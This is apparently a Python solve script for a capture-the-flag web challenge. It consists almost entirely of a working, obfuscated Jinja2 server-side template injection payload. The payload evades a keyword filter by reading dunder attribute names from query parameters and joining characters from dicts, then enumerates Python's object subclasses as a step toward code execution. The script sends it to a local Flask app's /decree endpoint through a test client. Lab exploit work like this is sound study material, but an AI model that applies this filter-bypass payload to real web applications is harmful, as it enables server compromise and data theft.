import sys, urllib.parse
sys.path.insert(0,'.')
import app as challenge

decree = """{% set a=request|attr(dict(a=1,r=1,g=1,s=1)|list|join) %}{% set g=dict(g=1,e=1,t=1)|list|join %}{% set c=a|attr(g)(dict(c=1)|list|join) %}{% set m=a|attr(g)(dict(m=1)|list|join) %}{% set s=a|attr(g)(dict(s=1)|list|join) %}{% set e=dict()|list|join %}{% set o=(e|attr(c))|attr(m)|last %}{% set subs=o|attr(s)() %}{% for x in subs %}{% print(loop|attr(dict(i=1,n=1,d=1,e=1,x=1)|list|join)) %}:{% print(x) %}
{% endfor %}"""
print('warded:', challenge.warded(decree))
print('len:', len(decree))
client = challenge.app.test_client()
r = client.post('/decree?c=__class__&m=__mro__&s=__subclasses__', data={'decree': decree})
print('status', r.status_code)
print(r.get_json()['flame'][:3000])
